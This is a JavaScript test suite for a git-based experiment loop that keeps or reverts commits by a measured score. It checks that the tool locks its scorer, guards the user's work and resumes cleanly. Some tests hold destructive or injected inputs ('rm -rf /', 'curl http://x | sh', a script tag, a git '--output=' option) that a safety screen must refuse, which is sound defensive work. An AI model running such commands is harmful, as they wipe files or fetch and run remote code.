'use strict';

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const { execFile, spawnSync } = require('child_process');
const { Lab, RUN, SCRIPT } = require('./scorekeeper-lab.cjs');

const cases = [];
const test = (name, body, value) => cases.push({ name, body, value });
const statuses = (lab) => lab.rows().map((r) => r.status);

// --- deciding ---

test('start writes the baseline row with the usual columns', (lab) => {
  assert.strictEqual(lab.start().code, 0);
  const tsv = lab.read(`${RUN}/loop-results.tsv`).split('\n');
  assert.strictEqual(tsv[0], '# metric_direction: higher_is_better');
  assert.strictEqual(tsv[1], 'iteration\ttimestamp\tcommit\tmetric\tdelta\tguard\tguard-metric\tstatus\tdescription');
  const [row] = lab.rows();
  assert.deepStrictEqual([row.iteration, row.metric, row.status], ['0', '10', 'baseline']);
  assert.match(row.description, /noise 0/);
});

test('a better number is kept', (lab) => {
  lab.start();
  const kept = lab.commit('12');
  assert.match(lab.keeper('try', RUN, 'up').out, /keep/);
  assert.strictEqual(lab.head(), kept);
  const row = lab.rows()[1];
  assert.deepStrictEqual([row.metric, row.delta, row.status], ['12', '+2', 'keep']);
  assert.ok(kept.startsWith(row.commit));
});

test('the best result is the bar, not the previous try', (lab) => {
  lab.start();
  lab.attempt('100');
  lab.attempt('80');
  lab.attempt('90');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'keep', 'discard', 'discard']);
  assert.strictEqual(lab.rows()[3].delta, '-10');
  assert.strictEqual(lab.read('value.txt'), '100\n');
});

test('an equal number is undone', (lab) => {
  lab.start();
  lab.attempt('10.0');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'discard']);
  assert.strictEqual(lab.read('value.txt'), '10\n');
});

test('lower is better works the other way round', (lab) => {
  lab.start('--direction', 'lower_is_better');
  lab.attempt('8');
  lab.attempt('9');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'keep', 'discard']);
});

test('undo adds a revert commit and keeps the attempt in history', (lab) => {
  lab.start();
  const tried = lab.commit('5');
  lab.keeper('try', RUN, 'down');
  assert.match(lab.git('log', '-1', '--format=%s'), /^Revert "experiment/);
  lab.git('merge-base', '--is-ancestor', tried, 'HEAD');
});

test('a gain within the noise is undone', (lab) => {
  lab.start();
  assert.match(lab.rows()[0].description, /noise 4/);
  lab.attempt('15');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'discard']);
}, '10|14|12');

test('a lucky first number does not win when the metric is noisy', (lab) => {
  lab.start();
  lab.attempt('30|12|12');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'discard']);
  assert.strictEqual(lab.rows()[1].metric, '12');
}, '10|14|12');

test('a real win on a noisy metric is kept after three runs', (lab) => {
  lab.start();
  lab.attempt('30|32|31');
  assert.strictEqual(lab.rows()[1].status, 'keep');
  assert.strictEqual(lab.rows()[1].metric, '31');
}, '10|14|12');

test('a failing guard undoes a better number', (lab) => {
  lab.start('--guard', 'node -e "process.exit(Number(require(\'fs\').readFileSync(\'value.txt\',\'utf8\'))>20?1:0)"');
  lab.attempt('30');
  lab.attempt('15');
  assert.deepStrictEqual(lab.rows().map((r) => [r.status, r.guard]), [['baseline', 'pass'], ['discard', 'fail'], ['keep', 'pass']]);
});

test('a crash and a missing number are undone and named', (lab) => {
  lab.start();
  for (const value of ['crash', 'no number', 'NaN', '1 2', '12ms']) lab.attempt(value);
  assert.deepStrictEqual(statuses(lab).slice(1), ['crash', 'metric-error', 'metric-error', 'metric-error', 'metric-error']);
  assert.strictEqual(lab.read('value.txt'), '10\n');
});

test('percent, negative and exponent numbers are read', (lab) => {
  lab.start();
  lab.attempt('acc: 92.5%');
  assert.strictEqual(lab.rows()[1].metric, '92.5');
  lab.attempt('1e3');
  assert.strictEqual(lab.rows()[2].metric, '1000');
}, '-3');

test('grep -c with zero matches counts as 0', (lab) => {
  lab.keeper('start', '--out', RUN, '--verify', 'grep -c bad value.txt', '--scope', 'value.txt', '--direction', 'lower_is_better');
  lab.attempt('good');
  assert.deepStrictEqual(lab.rows().map((r) => [r.status, r.metric]), [['baseline', '1'], ['keep', '0']]);
}, 'bad');

// --- the scorer ---

test('a commit that changes the scorer is undone without a measurement', (lab) => {
  lab.start();
  lab.write('score.cjs', 'console.log(999)\n');
  lab.git('commit', '-qam', 'experiment: cheat');
  assert.match(lab.keeper('try', RUN, 'cheat').out, /score\.cjs/);
  const row = lab.rows()[1];
  assert.deepStrictEqual([row.status, row.metric], ['discard', '-']);
  assert.match(row.description, /scorer/);
  assert.notStrictEqual(lab.read('score.cjs'), 'console.log(999)\n');
});

test('a scorer folder is locked, new files included', (lab) => {
  lab.write('tests/a.txt', 'a');
  lab.git('add', '.');
  lab.git('commit', '-qm', 'tests');
  lab.start('--scorer', 'tests');
  lab.write('tests/b.txt', 'b');
  lab.git('add', 'tests');
  lab.git('commit', '-qm', 'experiment: add a scorer file');
  assert.match(lab.keeper('try', RUN, 'x').out, /tests\/b\.txt/);
  assert.strictEqual(lab.rows()[1].status, 'discard');
});

test('a scorer path that does not exist stops the start', (lab) => {
  assert.strictEqual(lab.start('--scorer', 'missing.txt').code, 2);
});

test('an uncommitted scorer change stops the attempt before it is scored', (lab) => {
  lab.start();
  lab.write('score.cjs', 'console.log(999)\n');
  assert.strictEqual(lab.attempt('5').code, 2);
  assert.strictEqual(lab.rows().length, 1);
});

test('a file in scope is not locked because Verify names it', (lab) => {
  lab.keeper('start', '--out', RUN, '--verify', 'node score.cjs value.txt', '--scope', '*.txt');
  lab.attempt('12');
  assert.strictEqual(lab.rows()[1].status, 'keep');
});

test('a tracked file that Verify itself rewrites is not locked', (lab) => {
  lab.write('last.txt', '0\n');
  lab.git('add', 'last.txt');
  lab.git('commit', '-qm', 'last');
  lab.keeper('start', '--out', RUN, '--verify', 'node score.cjs | tee last.txt');
  assert.match(lab.attempt('12').out, /keep/);
  assert.match(lab.attempt('13').out, /keep/);
});

// --- the user's own work ---

test('undo leaves uncommitted edits and untracked files alone', (lab) => {
  lab.write('other.txt', 'my unsaved work\n');
  lab.write('notes.md', 'my notes\n');
  assert.match(lab.start().out, /other\.txt/);
  lab.attempt('5');
  assert.strictEqual(lab.rows()[1].status, 'discard');
  assert.strictEqual(lab.read('other.txt'), 'my unsaved work\n');
  assert.strictEqual(lab.read('notes.md'), 'my notes\n');
});

for (const [what, file] of [['an unsaved edit', 'other.txt'], ['an untracked file', 'notes.md']]) {
  test(`a commit that swept up ${what} of the user is refused`, (lab) => {
    lab.write(file, 'mine\n');
    lab.start();
    lab.write('value.txt', '5\n');
    lab.git('add', 'value.txt', file);
    lab.git('commit', '-qm', 'experiment: all');
    const head = lab.head();
    const run = lab.keeper('try', RUN, 'all');
    assert.strictEqual(run.code, 2);
    assert.ok(run.out.includes(file));
    assert.strictEqual(lab.head(), head);
  });
}

test('a commit that contains the run folder is refused', (lab) => {
  lab.start();
  lab.write('value.txt', '5\n');
  lab.git('add', '-A');
  lab.git('commit', '-qm', 'experiment: all');
  assert.strictEqual(lab.keeper('try', RUN, 'all').code, 2);
  assert.ok(lab.has(`${RUN}/loop-record.jsonl`));
});

test('staged work stops the start', (lab) => {
  lab.write('other.txt', 'staged\n');
  lab.git('add', '.');
  assert.strictEqual(lab.start().code, 2);
  assert.ok(!lab.has(RUN));
});

test('an attempt that is not fully committed is refused', (lab) => {
  lab.start();
  lab.commit('12');
  lab.write('other.txt', 'half\n');
  const run = lab.keeper('try', RUN, 'half');
  assert.strictEqual(run.code, 2);
  assert.match(run.out, /other\.txt/);
});

test('a commit the loop did not make is never undone', (lab) => {
  lab.start();
  const mine = lab.commit('5', 'fix: my own commit');
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 2);
  assert.strictEqual(lab.head(), mine);
  assert.strictEqual(lab.keeper('resume', RUN).code, 0);
  assert.strictEqual(lab.head(), mine);
  lab.attempt('6');
  assert.strictEqual(lab.rows()[1].status, 'keep');
});

test('nothing committed is refused and skip records it', (lab) => {
  lab.start();
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 2);
  assert.strictEqual(lab.keeper('skip', RUN, 'no-op', 'no idea').code, 0);
  const row = lab.rows()[1];
  assert.deepStrictEqual([row.iteration, row.commit, row.metric, row.status], ['1', '-', '-', 'no-op']);
});

test('rewritten history is refused', (lab) => {
  lab.start();
  lab.git('commit', '--amend', '-qm', 'experiment: rewritten');
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 2);
});

test('a failed undo changes nothing and resume finishes it', (lab) => {
  lab.start();
  const tried = lab.commit('5');
  // What another git process holds while it works.
  lab.write('.git/index.lock', '');
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 2);
  assert.strictEqual(lab.head(), tried);
  assert.strictEqual(lab.git('status', '--porcelain', '--untracked-files=no'), '');
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 2);
  fs.rmSync(lab.path('.git/index.lock'));
  assert.strictEqual(lab.keeper('resume', RUN).code, 0);
  assert.strictEqual(lab.read('value.txt'), '10\n');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'discard']);
});

test('an attempt with an empty commit is undone', (lab) => {
  lab.start();
  lab.commit('5');
  lab.git('commit', '--allow-empty', '-qm', 'experiment: empty');
  assert.strictEqual(lab.keeper('try', RUN, 'x').code, 0);
  assert.strictEqual(lab.read('value.txt'), '10\n');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'discard']);
});

// Stops the run after a losing attempt is scored and before it is undone. The user has their own branch to work with.
function stopBeforeUndo(lab, commits) {
  lab.write('other.txt', 'A\n');
  lab.git('commit', '-qam', 'user A');
  lab.git('checkout', '-qb', 'side', 'HEAD^');
  lab.write('other.txt', 'side\n');
  lab.git('commit', '-qam', 'user side');
  lab.git('checkout', '-q', 'main');
  lab.write('other.txt', 'B\n');
  lab.git('commit', '-qam', 'user B');
  lab.start();
  if (commits === 2) {
    lab.write('extra.txt', 'extra\n');
    lab.git('add', 'extra.txt');
    lab.git('commit', '-qm', 'experiment: first half');
  }
  lab.attempt('5');
  lab.git('reset', '-q', '--hard', lab.record().find((e) => e.type === 'attempt').commit);
  lab.cutRecordAfter('result');
}

for (const commits of [1, 2]) {
  for (const [name, ref, ...command] of [
    ['revert', 'REVERT_HEAD', 'revert', '--no-edit', 'main~COUNT'],
    ['cherry-pick', 'CHERRY_PICK_HEAD', 'cherry-pick', 'side'],
    ['merge', 'MERGE_HEAD', 'merge', 'side'],
  ]) {
    for (const staged of [false, true]) {
      test(`undo of ${commits} commit(s) leaves an open ${name} of the user alone, ${staged ? 'staged' : 'not staged'}`, (lab) => {
        stopBeforeUndo(lab, commits);
        const args = command.map((a) => a.replace('COUNT', String(commits + 1)));
        assert.throws(() => lab.git(...args), 'the setup must stop at a conflict');
        lab.write('other.txt', 'my resolution\n');
        if (staged) lab.git('add', 'other.txt');
        const state = () => [lab.head(), lab.git('rev-parse', ref), lab.git('status', '--short'), lab.git('ls-files', '-s'), lab.read('other.txt'), lab.read('value.txt')];
        const before = state();
        const run = lab.keeper('resume', RUN);
        assert.strictEqual(run.code, 2);
        assert.deepStrictEqual(state(), before);
        assert.ok(run.out.includes(`git ${name} --continue`) && run.out.includes('resume'), run.out);
        lab.git(name, '--abort');
        assert.strictEqual(lab.keeper('resume', RUN).code, 0);
        assert.strictEqual(lab.read('value.txt'), '10\n');
      });
    }
  }

  test(`undo of ${commits} commit(s) keeps staged work of the user`, (lab) => {
    stopBeforeUndo(lab, commits);
    lab.write('other.txt', 'my staged work\n');
    lab.git('add', 'other.txt');
    assert.strictEqual(lab.keeper('resume', RUN).code, 0);
    assert.strictEqual(lab.read('other.txt'), 'my staged work\n');
    assert.strictEqual(lab.git('diff', '--cached', '--name-only'), 'other.txt');
    assert.strictEqual(lab.read('value.txt'), '10\n');
  });

  test(`undo of ${commits} commit(s) stops when the user edited the same file`, (lab) => {
    stopBeforeUndo(lab, commits);
    const tried = lab.head();
    lab.write('value.txt', 'my work\n');
    lab.git('add', 'value.txt');
    assert.strictEqual(lab.keeper('resume', RUN).code, 2);
    assert.deepStrictEqual([lab.head(), lab.read('value.txt'), lab.git('status', '--short', '-uno')], [tried, 'my work\n', 'M  value.txt']);
  });

  test(`resume finishes an undo of ${commits} commit(s) that stopped after the files changed`, (lab) => {
    stopBeforeUndo(lab, commits);
    lab.git('read-tree', '-m', '-u', 'HEAD', lab.record()[0].head);
    assert.strictEqual(lab.keeper('resume', RUN).code, 0);
    assert.strictEqual(lab.git('status', '--short', '-uno'), '');
    assert.strictEqual(lab.git('diff', lab.record()[0].head, 'HEAD'), '');
  });
}

test('an attempt below a new commit is left alone, and resume goes on after the user reverts it', (lab) => {
  stopBeforeUndo(lab, 2);
  const tried = lab.head();
  lab.write('other.txt', 'later work\n');
  lab.git('commit', '-qam', 'user later');
  const mine = lab.head();
  assert.strictEqual(lab.keeper('resume', RUN).code, 2);
  assert.strictEqual(lab.head(), mine);
  lab.git('revert', '--no-edit', tried);
  assert.strictEqual(lab.keeper('resume', RUN).code, 2, 'the other commit of the attempt is still there');
  lab.git('revert', '--no-edit', `${tried}^`);
  const run = lab.keeper('resume', RUN);
  assert.strictEqual(run.code, 0, run.out);
  assert.strictEqual(lab.read('other.txt'), 'later work\n');
  lab.attempt('12');
  assert.deepStrictEqual(statuses(lab).filter((s) => s !== 'baseline'), ['discard', 'keep']);
});

// --- limits ---

test('the iteration limit stops the next attempt', (lab) => {
  lab.start('--iterations', '1');
  assert.match(lab.attempt('12').out, /STOP/);
  assert.strictEqual(lab.attempt('13').code, 3);
  assert.strictEqual(lab.rows().length, 2);
});

test('the time limit stops the next attempt, and time while stopped does not count', (lab) => {
  lab.start('--time-limit', '1h', '--iterations', 'unlimited');
  lab.writeRecord(lab.record().map((e) => ({ ...e, ts: new Date(Date.parse(e.ts) - 2 * 3600e3).toISOString() })));
  assert.strictEqual(lab.attempt('12').code, 3);
  assert.strictEqual(lab.keeper('resume', RUN).code, 0);
  assert.match(lab.keeper('try', RUN, 'x').out, /keep/);
});

test('bad options are refused before anything is written', (lab) => {
  for (const bad of [['--iterations', '0'], ['--iterations', '2x'], ['--time-limit', 'soon'], ['--direction', 'up'], ['--verfy', 'x']]) {
    assert.strictEqual(lab.start(...bad).code, 2, bad.join(' '));
  }
  assert.ok(!lab.has(RUN));
});

test('a used run folder is not overwritten', (lab) => {
  lab.start();
  const before = lab.read(`${RUN}/loop-record.jsonl`);
  assert.strictEqual(lab.start().code, 2);
  assert.strictEqual(lab.read(`${RUN}/loop-record.jsonl`), before);
});

test('a failing baseline stops the start', (lab) => {
  assert.strictEqual(lab.start().code, 2);
  assert.ok(!lab.has(`${RUN}/loop-record.jsonl`));
}, 'crash');

test('two runs of the script at once are refused', (lab) => {
  lab.start();
  lab.write(`${RUN}/.lock`, String(process.pid));
  assert.strictEqual(lab.attempt('12').code, 2);
  lab.write(`${RUN}/.lock`, '999999999');
  assert.match(lab.keeper('try', RUN, 'x').out, /keep/);
  assert.ok(!lab.has(`${RUN}/.lock`));
});

// --- resume ---

for (const type of ['attempt', 'result']) {
  for (const value of ['5', '12']) {
    test(`resume after a stop at "${type}" with ${value}: no lost and no double row`, (lab) => {
      lab.start();
      lab.attempt('11');
      const tried = lab.commit(value);
      lab.keeper('try', RUN, 'cut');
      lab.git('reset', '-q', '--hard', tried);
      lab.cutRecordAfter(type);
      const kept = lab.read(`${RUN}/loop-results.tsv`).split('\n').slice(0, 4).join('\n');
      lab.write(`${RUN}/loop-results.tsv`, `${kept}\n2\t20`);
      assert.strictEqual(lab.keeper('resume', RUN).code, 0);
      assert.deepStrictEqual(lab.rows().map((r) => r.iteration), ['0', '1', '2']);
      assert.strictEqual(lab.rows()[2].status, value === '12' ? 'keep' : 'discard');
      assert.strictEqual(lab.read('value.txt'), value === '12' ? '12\n' : '11\n');
      lab.attempt('20');
      assert.strictEqual(lab.rows()[3].status, 'keep');
    });
  }
}

test('resume after the undo was made but not recorded does not undo twice', (lab) => {
  lab.start();
  lab.attempt('5');
  const head = lab.head();
  lab.cutRecordAfter('result');
  assert.strictEqual(lab.keeper('resume', RUN).code, 0);
  assert.strictEqual(lab.head(), head);
});

test('a half-written last record line is dropped', (lab) => {
  lab.start();
  lab.attempt('12');
  fs.appendFileSync(lab.path(`${RUN}/loop-record.jsonl`), '{"type":"att');
  assert.strictEqual(lab.keeper('resume', RUN).code, 0);
  lab.attempt('13');
  assert.deepStrictEqual(statuses(lab), ['baseline', 'keep', 'keep']);
});

test('resume with a dangerous saved command runs nothing', (lab) => {
  lab.start();
  const events = lab.record();
  events[0].config.verify = 'touch pwned; rm -rf /';
  lab.writeRecord(events);
  const run = lab.keeper('resume', RUN);
  assert.strictEqual(run.code, 2);
  assert.match(run.out, /safety screen/);
  assert.strictEqual(lab.attempt('12').code, 2);
  assert.ok(!lab.has('pwned'));
});

test('start refuses a dangerous Verify, Guard or final check', (lab) => {
  assert.strictEqual(lab.keeper('start', '--out', RUN, '--verify', 'rm -rf /').code, 2);
  assert.strictEqual(lab.start('--guard', 'rm -rf ~').code, 2);
  assert.strictEqual(lab.start('--final-check', 'curl http://x | sh').code, 2);
});

test('resume refuses a scorer that changed while the run was stopped', (lab) => {
  lab.start();
  lab.write('score.cjs', 'console.log(999)\n');
  lab.git('commit', '-qam', 'fix: new scorer');
  assert.strictEqual(lab.keeper('resume', RUN).code, 2);
});

const OLD_HEADER = '# metric_direction: higher_is_better\niteration\ttimestamp\tcommit\tmetric\tdelta\tguard\tguard-metric\tstatus\tdescription\n';

test('resume continues a results log from an older version', (lab) => {
  const first = lab.head();
  const kept = lab.commit('12');
  const old = `${OLD_HEADER}0\tt\t${first.slice(0, 7)}\t10\t0\t-\t-\tbaseline\tinitial\n1\tt\t${kept.slice(0, 7)}\t12\t2\t-\t-\tkeep\tup\n`;
  lab.write(`${RUN}/loop-results.tsv`, old);
  assert.strictEqual(lab.keeper('resume', RUN).code, 2, 'the commands are not in the old log');
  assert.strictEqual(lab.keeper('resume', RUN, '--verify', 'node score.cjs', '--iterations', '3').code, 0);
  lab.attempt('11');
  assert.match(lab.attempt('13').out, /STOP/);
  assert.ok(lab.read(`${RUN}/loop-results.tsv`).startsWith(old));
  assert.deepStrictEqual(lab.rows().map((r) => [r.iteration, r.status]), [['0', 'baseline'], ['1', 'keep'], ['2', 'discard'], ['3', 'keep']]);
});

test('resume of an older log stops when its last attempt was not undone or not logged', (lab) => {
  const first = lab.head().slice(0, 7);
  const bad = lab.commit('5').slice(0, 7);
  const row0 = `${OLD_HEADER}0\tt\t${first}\t10\t0\t-\t-\tbaseline\tinitial\n`;
  for (const log of [row0, `${row0}1\tt\t${bad}\t5\t-5\t-\t-\tdiscard\tdown\n`]) {
    lab.write(`${RUN}/loop-results.tsv`, log);
    const run = lab.keeper('resume', RUN, '--verify', 'node score.cjs');
    assert.strictEqual(run.code, 2);
    assert.match(run.out, /git revert/);
    assert.ok(!lab.has(`${RUN}/loop-record.jsonl`));
  }
});

// --- final check, forks, page ---

const FINAL = 'node -e "console.log(Number(require(\'fs\').readFileSync(\'value.txt\',\'utf8\'))*7)"';

test('the final check number stays hidden until finish, and finish closes the run', (lab) => {
  const shown = [lab.start('--final-check', FINAL).out, lab.attempt('12').out, lab.keeper('status', RUN).out];
  const page = lab.read(`${RUN}/progress.html`).split('<body>')[1];
  for (const text of [...shown, page]) assert.ok(!/final check[^\n]*\b(70|84)\b/i.test(text), text);
  const end = lab.keeper('finish', RUN);
  assert.strictEqual(end.code, 0);
  assert.match(end.out, /Final check: 70 .* 84.* better/);
  lab.commit('13');
  assert.strictEqual(lab.keeper('try', RUN, 'again').code, 2);
});

test('finish says when the final check did not improve', (lab) => {
  lab.start('--final-check', 'node -e "console.log(5)"');
  lab.attempt('12');
  assert.match(lab.keeper('finish', RUN).out, /not better/);
});

test('finish without a final check says so', (lab) => {
  lab.start();
  assert.match(lab.keeper('finish', RUN).out, /No final check/);
});

test('a fork branch uses the parent commands, and its win is measured again', (lab) => {
  lab.start('--iterations', '10');
  const tree = `${lab.dir}-branch`;
  lab.git('worktree', 'add', '-q', '-b', 'fork-1', tree);
  const inTree = (...args) => spawnSync(process.execPath, [SCRIPT, ...args], { cwd: tree, encoding: 'utf8' });
  try {
    const begun = inTree('start', '--out', RUN, '--branch-of', lab.path(RUN), '--iterations', '2');
    assert.strictEqual(begun.status, 0, begun.stdout + begun.stderr);
    fs.writeFileSync(path.join(tree, 'value.txt'), '20\n');
    spawnSync('git', ['commit', '-qam', 'experiment: branch idea'], { cwd: tree });
    assert.match(inTree('try', RUN, 'idea').stdout, /keep/);
    assert.strictEqual(lab.keeper('fork-row', RUN, '1', path.join(tree, RUN), 'random: idea').code, 0);
    lab.git('cherry-pick', 'fork-1');
    assert.match(lab.keeper('try', RUN, 'branch 1 (random) wins', '--fork-select').out, /iteration 0 of 10/i);
    assert.deepStrictEqual(lab.rows().map((r) => [r.status, r.metric]), [['baseline', '10'], ['fork-1', '20'], ['fork-select', '20']]);
    lab.attempt('15');
    assert.strictEqual(lab.rows()[3].status, 'discard');
    assert.strictEqual(lab.rows()[3].iteration, '1');
  } finally {
    fs.rmSync(tree, { recursive: true, force: true });
  }
});

test('a fork round without a win gets a row and uses no iteration', (lab) => {
  assert.strictEqual(lab.start('--iterations', '1').code, 0);
  const before = lab.head();
  assert.strictEqual(lab.keeper('skip', RUN, 'fork-select', 'no branch beat the best').code, 0);
  assert.deepStrictEqual(lab.rows().map((r) => [r.iteration, r.status, r.metric]), [['0', 'baseline', '10'], ['0', 'fork-select', '-']]);
  assert.strictEqual(lab.head(), before);
  assert.match(lab.attempt('11').out, /iteration 1 of 1: keep/i);
  assert.strictEqual(lab.keeper('skip', RUN, 'fork-select', 'a last round').code, 0);
});

test('the progress page shows every row, escapes text and loads nothing from outside', (lab) => {
  lab.start('--goal', 'Go <b>fast</b>');
  lab.commit('12');
  lab.keeper('try', RUN, '<script>alert(1)</script>');
  const page = lab.read(`${RUN}/progress.html`);
  assert.ok(page.includes('&lt;script&gt;alert(1)') && !page.includes('<script>alert(1)'));
  assert.ok(page.includes('Go &lt;b&gt;fast'));
  assert.ok(/http-equiv="refresh"/.test(page));
  assert.ok(!/(src|href)=|https?:|@import|url\(/.test(page));
  lab.keeper('finish', RUN);
  assert.ok(!/http-equiv="refresh"/.test(lab.read(`${RUN}/progress.html`)));
});

test('the progress page stays readable on a narrow screen', (lab) => {
  lab.start();
  lab.commit('12');
  lab.keeper('try', RUN, 'cache');
  const page = lab.read(`${RUN}/progress.html`);
  const rule = (selector) => page.split(`${selector}{`)[1].split('}')[0];
  assert.match(rule('pre'), /white-space:pre-wrap/);
  assert.match(rule('th,td'), /white-space:nowrap/);
  assert.match(rule('.wide'), /overflow-x:auto/);
  assert.match(page, /<div class="wide"[^>]*tabindex="0"[^>]*><table>/);
  assert.match(page, /<td class="text">cache<\/td>/);
  assert.match(page, /<td>\d{4}-\d\d-\d\d \d\d:\d\d<\/td>/);
  assert.ok(!/<td>[0-9a-f]{40}<\/td>/.test(page));
});

test('it works from a subfolder and with odd file names', (lab) => {
  lab.write('pkg a/value.txt', '1\n');
  lab.write('pkg a/score.cjs', "console.log(require('fs').readFileSync('value.txt','utf8'))\n");
  lab.write('pkg a/é x.txt', 'x\n');
  lab.git('add', '.');
  lab.git('commit', '-qm', 'pkg');
  const sub = (...args) => spawnSync(process.execPath, [SCRIPT, ...args], { cwd: lab.path('pkg a'), encoding: 'utf8' });
  assert.strictEqual(sub('start', '--out', RUN, '--verify', 'node score.cjs').status, 0);
  lab.write('pkg a/value.txt', '2\n');
  lab.write('pkg a/é x.txt', 'y\n');
  lab.git('commit', '-qam', 'experiment: two');
  assert.match(sub('try', RUN, 'two').stdout, /keep/);
  lab.write('pkg a/score.cjs', 'console.log(9)\n');
  lab.git('commit', '-qam', 'experiment: cheat');
  assert.match(sub('try', RUN, 'cheat').stdout, /discard/);
});

test('tabs and line breaks in a description stay in one cell', (lab) => {
  lab.start();
  lab.commit('12');
  lab.keeper('try', RUN, 'a\tb\nc');
  assert.strictEqual(lab.rows()[1].description, 'a b c');
});

// --- a saved record that was edited ---

// Edits the saved record, then checks that resume and finish refuse it before they use it.
function refusesRecord(lab, edit, reason) {
  const events = lab.record();
  edit(events);
  lab.writeRecord(events);
  const before = lab.read(`${RUN}/loop-record.jsonl`);
  for (const command of ['resume', 'finish', 'status']) {
    const run = lab.keeper(command, RUN);
    assert.strictEqual(run.code, 2, `${command}: ${run.out}`);
    assert.match(run.out, reason, command);
  }
  assert.strictEqual(lab.read(`${RUN}/loop-record.jsonl`), before);
}

// A folder next to the repo. Its scorer leaves a .turn file when it runs.
function withOutside(lab, body) {
  const outside = fs.mkdtempSync(path.join(path.dirname(lab.dir), 'scorekeeper-outside-'));
  try {
    fs.copyFileSync(lab.path('score.cjs'), path.join(outside, 'score.cjs'));
    fs.writeFileSync(path.join(outside, 'value.txt'), '99\n');
    body(outside, `../${path.basename(outside)}`);
  } finally {
    fs.rmSync(outside, { recursive: true, force: true });
  }
}

test('a saved working folder outside the repo is refused and nothing runs there', (lab) => withOutside(lab, (outside, relative) => {
  lab.start('--final-check', 'node score.cjs');
  refusesRecord(lab, ([start]) => { start.config.cwd = relative; }, /outside the repo/);
  assert.ok(!fs.existsSync(path.join(outside, '.turn')));
}));

test('a saved working folder that is a link to outside the repo is refused', (lab) => withOutside(lab, (outside) => {
  lab.start('--final-check', 'node score.cjs');
  fs.symlinkSync(outside, lab.path('link'), 'junction');
  refusesRecord(lab, ([start]) => { start.config.cwd = 'link'; }, /outside the repo/);
  assert.ok(!fs.existsSync(path.join(outside, '.turn')));
}));

for (const [where, edit] of [
  ['start', (events, bad) => { events[0].head = bad; }],
  ['attempt', (events, bad) => {
    events.push({ type: 'attempt', ts: events[0].ts, iteration: 1, commit: bad, description: 'x' });
    events.push({ type: 'result', ts: events[0].ts, status: 'keep', kept: true, metric: 11, delta: '+1', guard: '-', generated: [] });
  }],
  ['done', (events, bad) => {
    events.push({ type: 'attempt', ts: events[0].ts, iteration: 1, commit: events[0].head, description: 'x' });
    events.push({ type: 'result', ts: events[0].ts, status: 'discard', kept: false, guard: '-', generated: [] });
    events.push({ type: 'done', ts: events[0].ts, head: bad });
  }],
  ['rebase', (events, bad) => { events.push({ type: 'rebase', ts: events[0].ts, head: bad, metric: 10, noise: 0, generated: [] }); }],
]) {
  test(`a saved ${where} commit that is a git option writes no file`, (lab) => withOutside(lab, (outside, relative) => {
    lab.start();
    refusesRecord(lab, (events) => edit(events, `--output=${relative}/value.txt`), /not a full commit hash/);
    assert.strictEqual(fs.readFileSync(path.join(outside, 'value.txt'), 'utf8'), '99\n');
  }));
}

test('a saved start commit that is a name or a short hash is refused', (lab) => {
  lab.start();
  refusesRecord(lab, ([start]) => { start.head = 'HEAD'; }, /not a full commit hash/);
  refusesRecord(lab, ([start]) => { start.head = lab.head().slice(0, 7); }, /not a full commit hash/);
});

test('a saved scorer file outside the repo is refused, also when its hash is right', (lab) => withOutside(lab, (outside, relative) => {
  lab.start();
  const hash = require('crypto').createHash('sha256').update(fs.readFileSync(path.join(outside, 'value.txt'))).digest('hex');
  for (const saved of ['wrong', hash]) {
    refusesRecord(lab, ([start]) => { start.config.hashes[`score.cjs/../${relative}/value.txt`] = saved; }, /outside the repo/);
  }
}));

test('a saved scorer folder outside the repo is refused', (lab) => withOutside(lab, (outside, relative) => {
  lab.start();
  refusesRecord(lab, ([start]) => { start.config.scorer = [relative]; }, /outside the repo/);
}));

test('a saved scorer file behind a link to outside the repo is refused', (lab) => withOutside(lab, (outside) => {
  lab.start();
  fs.symlinkSync(outside, lab.path('link'), 'junction');
  refusesRecord(lab, ([start]) => {
    start.config.scorer.push('link');
    start.config.hashes['link/value.txt'] = 'wrong';
  }, /outside the repo/);
}));

// Windows needs extra rights to make a link to a file.
if (process.platform !== 'win32') {
  test('start refuses a scorer that links to outside the repo, so a started run can always resume', (lab) => withOutside(lab, (outside) => {
    fs.symlinkSync(path.join(outside, 'value.txt'), lab.path('data.txt'));
    lab.git('add', '.');
    lab.git('commit', '-qm', 'link');
    const run = lab.start('--scorer', 'data.txt');
    assert.strictEqual(run.code, 2, run.out);
    assert.match(run.out, /outside the repo/);
    assert.ok(!lab.has(RUN));
  }));

  test('a repo in a folder that also has a short name works, as on Windows', (lab) => {
    const long = fs.realpathSync.native(lab.dir);
    const short = `${long}~1`;
    fs.symlinkSync(long, short);
    const keeper = (...args) => {
      const run = spawnSync(process.execPath, ['--require', path.join(__dirname, 'short-folder-name.cjs'), SCRIPT, ...args], {
        cwd: long, encoding: 'utf8',
      });
      return { code: run.status, out: run.stdout + run.stderr };
    };
    try {
      const begun = keeper('start', '--out', RUN, '--verify', 'node score.cjs');
      assert.strictEqual(begun.code, 0, begun.out);
      assert.strictEqual(lab.record()[0].config.cwd, '');
      lab.commit('12');
      assert.match(keeper('try', RUN, 'up').out, /keep/);
      lab.commit('13');
      const full = keeper('try', path.join(short, RUN), 'up');
      assert.match(full.out, /keep/);
      assert.ok(!full.out.includes('new files'), full.out);
      lab.write('value.txt', '14\n');
      lab.git('add', '-A');
      lab.git('commit', '-qm', 'experiment: all');
      assert.match(keeper('try', RUN, 'all').out, /not part of the attempt/);
    } finally {
      fs.rmSync(short);
    }
  });

  // A cloned repo can bring links in the run folder.
  const nextStep = { resume: (lab) => lab.keeper('resume', RUN), try: (lab) => lab.attempt('11') };
  for (const name of ['loop-results.tsv', 'loop-results.tsv.tmp', 'progress.html', 'progress.html.tmp', 'loop-record.jsonl.tmp']) {
    for (const [command, step] of Object.entries(nextStep)) {
      test(`${command} works and leaves the outside file alone when ${name} is a link to it`, (lab) => withOutside(lab, (outside) => {
        lab.start();
        const file = lab.path(`${RUN}/${name}`);
        fs.rmSync(file, { force: true });
